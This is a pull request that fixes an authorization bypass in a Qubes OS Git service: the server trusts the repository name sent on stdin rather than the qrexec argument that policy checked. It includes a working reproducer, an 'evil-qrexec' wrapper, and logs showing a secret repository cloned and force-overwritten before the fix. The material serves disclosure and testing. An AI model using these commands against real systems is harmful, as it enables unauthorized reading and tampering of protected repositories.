Title: git: serve only the repository named in the qrexec call

The per-repository rules in `git/README.md` (`qubes.Git +REPO QUBE @anyvm ...`, "but no other") don't limit anything. A qube allowed only `qubes.Git+public` can clone and push every repository in sys-git, because `qubes.Git` takes the repository name from stdin and ignores the qrexec argument that dom0 policy checked.

From a qube allowed only `qubes.Git+public`:

```sh
printf 'git-upload-pack 3 secret\n0000' | qrexec-client-vm sys-git qubes.Git+public | head -c 200
```

This prints the ref advertisement of `secret`. With this PR the service exits when the name on stdin differs from `QREXEC_SERVICE_ARGUMENT`. The shipped `git-qrexec` sends the same name in both places, so normal clones and pushes don't change.

Tested on Qubes OS 4.3.2 (bare metal) with real qrexec. The `git.install` and `git.install_client` states were applied with `qubesctl` from main (`963a992`) and from this branch to a server and a client qube. The dom0 policy was the README example limited to `public`:

| From the client | main | this PR |
|---|---|---|
| clone, commit, push `public` with `git-qrexec` | works | works |
| clone `secret` with `git-qrexec` | Request refused | Request refused |
| reproducer above | `secret` refs | nothing |
| clone `secret` through the `public` grant | gets `key.txt` | refused |
| force-push into `secret` through the `public` grant | `secret` overwritten | `secret` unchanged |

Commands and full output: <PROOF_URL>

Both qubes were Fedora 44. The client's `/bin/sh` was switched to dash, as on the formula's Debian template. Under Fedora's bash 5.3, the background logging line in `git-qrexec` also reads git's stdin, and every clone hangs. That is a separate problem and this PR doesn't touch it.

<details><summary>Salt states applied with qubesctl, main</summary>

```
+ qubesctl --skip-dom0 --targets=e2e-k1b-git state.apply git.install   (stock files)
e2e-k1b-git:
            ID: /etc/qubes-rpc/qubes.Git
        Result: True
            ID: /rw/bind-dirs/etc/qubes-rpc/qubes.Git
        Result: True
            ID: /rw/config/qubes-bind-dirs.d/50_user.conf
        Result: True
            ID: /home/user/repos
        Result: True
  Succeeded: 4 (changed=4)
  Failed:    0
  Total states run:     4
  Total run time:  48.134 ms
+ qubesctl --skip-dom0 --targets=e2e-k1b-gitc state.apply git.install_client
e2e-k1b-gitc:
  Succeeded: 5 (changed=5)
  Failed:    0
  Total states run:     5
  Total run time:  83.342 ms
+ [e2e-k1b-gitc] ln -sf dash /usr/bin/sh && readlink -f /bin/sh
/usr/bin/dash
  (rc=0)
+ [e2e-k1b-git] sha256sum /etc/qubes-rpc/qubes.Git; grep -c QREXEC_SERVICE_ARGUMENT /etc/qubes-rpc/qubes.Git
c00fa0b94f9f182c32d594a07a7b06417b27525fd5d8d13e2af6b8bf9a223e05  /etc/qubes-rpc/qubes.Git
0
  (rc=1)
+ [e2e-k1b-gitc] ls -l ~/bin; tail -3 ~/.gitconfig
total 8
-rwxr-xr-x. 1 user user 141 Dec 12 09:35 add-remote
-rwxr-xr-x. 1 user user 187 Dec 12 09:35 git-qrexec
[protocol "ext"]
    allow = always
  (rc=0)
```

</details>

<details><summary>Salt states applied with qubesctl, this PR</summary>

```
+ qubesctl --skip-dom0 --targets=e2e-k1b-git state.apply git.install   (patched files)
e2e-k1b-git:
            ID: /etc/qubes-rpc/qubes.Git
        Result: True
            ID: /rw/bind-dirs/etc/qubes-rpc/qubes.Git
        Result: True
            ID: /rw/config/qubes-bind-dirs.d/50_user.conf
        Result: True
            ID: /home/user/repos
        Result: True
  Succeeded: 4 (changed=2)
  Failed:    0
  Total states run:     4
  Total run time: 125.225 ms
+ qubesctl --skip-dom0 --targets=e2e-k1b-gitc state.apply git.install_client
e2e-k1b-gitc:
+ [e2e-k1b-gitc] ln -sf dash /usr/bin/sh && readlink -f /bin/sh
sh: 1: /etc/profile.d/gmpopenh264.sh: [[: not found
sh: 62: /etc/profile.d/lang.sh: Syntax error: redirection unexpected
  (rc=2)
+ [e2e-k1b-git] sha256sum /etc/qubes-rpc/qubes.Git; grep -c QREXEC_SERVICE_ARGUMENT /etc/qubes-rpc/qubes.Git
b9dc300209d6e754643fe4ce7357ab51a95767cf8d004b9d3fd6c24ee075c543  /etc/qubes-rpc/qubes.Git
1
  (rc=0)
+ [e2e-k1b-gitc] ls -l ~/bin; tail -3 ~/.gitconfig
total 12
-rwxr-xr-x. 1 user user 141 Dec 12 09:35 add-remote
-rwxr-xr-x. 1 user user 194 Dec 12 09:35 evil-qrexec
-rwxr-xr-x. 1 user user 187 Dec 12 09:35 git-qrexec
[protocol "ext"]
    allow = always
  (rc=0)
```

</details>

<details><summary>Before (main 963a992): commands and output</summary>

```
# Sat Dec 12 09:35:51 AM UTC 2026
qubes-core-dom0-4.3.53-1.fc41.noarch
qubes-core-qrexec-4.3.15-1.fc41.x86_64
+ [e2e-k1b-gitc] cat > ~/bin/evil-qrexec <<"X"
#!/bin/sh
# same as git-qrexec, but names repository "public" in the qrexec call and "secret" on stdin
(echo $GIT_EXT_SERVICE 3 secret; exec cat) | qrexec-client-vm e2e-k1b-git qubes.Git+public
X
chmod +x ~/bin/evil-qrexec; rm -rf ~/t; mkdir ~/t
  (rc=0)
=== [stock] normal use: clone, commit, push public with the shipped git-qrexec (remote as add-remote sets it, VM name e2e-k1b-git)
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && git clone -q 'ext::git-qrexec e2e-k1b-git 3 public' public && cd public && cat README && echo stock >> README && git -c user.name=cli -c user.email=cli@e2e commit -qam 'client stock' && git push -q origin master && git log --oneline -1
public contents
aee3847 client stock
  (rc=0)
+ [e2e-k1b-git] git -C ~/repos/public log --oneline -2
aee3847 client stock
9d034e6 public initial
  (rc=0)
=== [stock] normal use: fetch public in a second repo set up like the README (git init + remote + pull)
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; mkdir ~/t/p2 && cd ~/t/p2 && git init -q && git remote add sg 'ext::git-qrexec e2e-k1b-git 3 public' && git pull -q sg master && git log --oneline -1
aee3847 client stock
  (rc=0)
=== [stock] policy: clone secret with the shipped git-qrexec (qubes.Git+secret is denied)
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && timeout 30 git clone -q 'ext::git-qrexec e2e-k1b-git 3 secret' secret-direct 2>&1 | tail -2; ls secret-direct 2>&1
Request refused
ls: cannot access 'secret-direct': No such file or directory
  (rc=2)
=== [stock] one-line reproducer: ask for qubes.Git+public, name secret on stdin
+ [e2e-k1b-gitc] printf 'git-upload-pack 3 secret\n0000' | timeout 30 qrexec-client-vm e2e-k1b-git qubes.Git+public | head -c 200; echo; echo "pipe rc=${PIPESTATUS[1]}"
010b953d56b0668932e86d5b1d342ed7f542aa6724cb HEAD\0multi_ack thin-pack side-band side-band-64k ofs-delta shallow deepen-since deepen-not deepen-relative no-progress include-tag multi_ack_detailed symre
pipe rc=
  (rc=0)
=== [stock] attack: clone secret through the public grant
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && timeout 30 git clone -q ext::evil-qrexec stolen 2>&1 | tail -2; cat stolen/key.txt 2>&1
TOKEN=only-for-trusted-qubes
  (rc=0)
=== [stock] attack: force-push into secret through the public grant
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && rm -rf x && git init -q -b master x && cd x && echo overwritten > README && git add README && git -c user.name=evil -c user.email=evil@e2e commit -qm 'overwritten by client' && timeout 30 git push -q --force ext::evil-qrexec master:master 2>&1 | tail -2; echo push-done
push-done
  (rc=0)
+ [e2e-k1b-git] git -C ~/repos/secret log --oneline master; tail -4 /tmp/log2
98e2286 overwritten by client
Params: git-receive-pack 3 secret
starting git-receive-pack /home/user/repos/secret
  (rc=0)
```

</details>

<details><summary>After (this PR): commands and output, including the regression checks</summary>

```
# Sat Dec 12 09:37:10 AM UTC 2026
+ [e2e-k1b-gitc] cat > ~/bin/evil-qrexec <<"X"
#!/bin/sh
# same as git-qrexec, but names repository "public" in the qrexec call and "secret" on stdin
(echo $GIT_EXT_SERVICE 3 secret; exec cat) | qrexec-client-vm e2e-k1b-git qubes.Git+public
X
chmod +x ~/bin/evil-qrexec; rm -rf ~/t; mkdir ~/t
  (rc=0)
=== [patched] normal use: clone, commit, push public with the shipped git-qrexec (remote as add-remote sets it, VM name e2e-k1b-git)
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && git clone -q 'ext::git-qrexec e2e-k1b-git 3 public' public && cd public && cat README && echo patched >> README && git -c user.name=cli -c user.email=cli@e2e commit -qam 'client patched' && git push -q origin master && git log --oneline -1
public contents
f2ba5e3 client patched
  (rc=0)
+ [e2e-k1b-git] git -C ~/repos/public log --oneline -2
f2ba5e3 client patched
8ed2cb3 public initial
  (rc=0)
=== [patched] normal use: fetch public in a second repo set up like the README (git init + remote + pull)
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; mkdir ~/t/p2 && cd ~/t/p2 && git init -q && git remote add sg 'ext::git-qrexec e2e-k1b-git 3 public' && git pull -q sg master && git log --oneline -1
f2ba5e3 client patched
  (rc=0)
=== [patched] policy: clone secret with the shipped git-qrexec (qubes.Git+secret is denied)
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && timeout 30 git clone -q 'ext::git-qrexec e2e-k1b-git 3 secret' secret-direct 2>&1 | tail -2; ls secret-direct 2>&1
Request refused
ls: cannot access 'secret-direct': No such file or directory
  (rc=2)
=== [patched] one-line reproducer: ask for qubes.Git+public, name secret on stdin
+ [e2e-k1b-gitc] printf 'git-upload-pack 3 secret\n0000' | timeout 30 qrexec-client-vm e2e-k1b-git qubes.Git+public | head -c 200; echo; echo "pipe rc=${PIPESTATUS[1]}"

pipe rc=
  (rc=0)
=== [patched] attack: clone secret through the public grant
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && timeout 30 git clone -q ext::evil-qrexec stolen 2>&1 | tail -2; cat stolen/key.txt 2>&1
cat: stolen/key.txt: No such file or directory
  (rc=1)
=== [patched] attack: force-push into secret through the public grant
+ [e2e-k1b-gitc] export PATH=~/bin:$PATH; cd ~/t && rm -rf x && git init -q -b master x && cd x && echo overwritten > README && git add README && git -c user.name=evil -c user.email=evil@e2e commit -qm 'overwritten by client' && timeout 30 git push -q --force ext::evil-qrexec master:master 2>&1 | tail -2; echo push-done
push-done
  (rc=0)
+ [e2e-k1b-git] git -C ~/repos/secret log --oneline master; tail -4 /tmp/log2
6647d8c secret initial
Params: git-receive-pack 3 secret
  (rc=0)
```

</details>

Written with AI assistance.
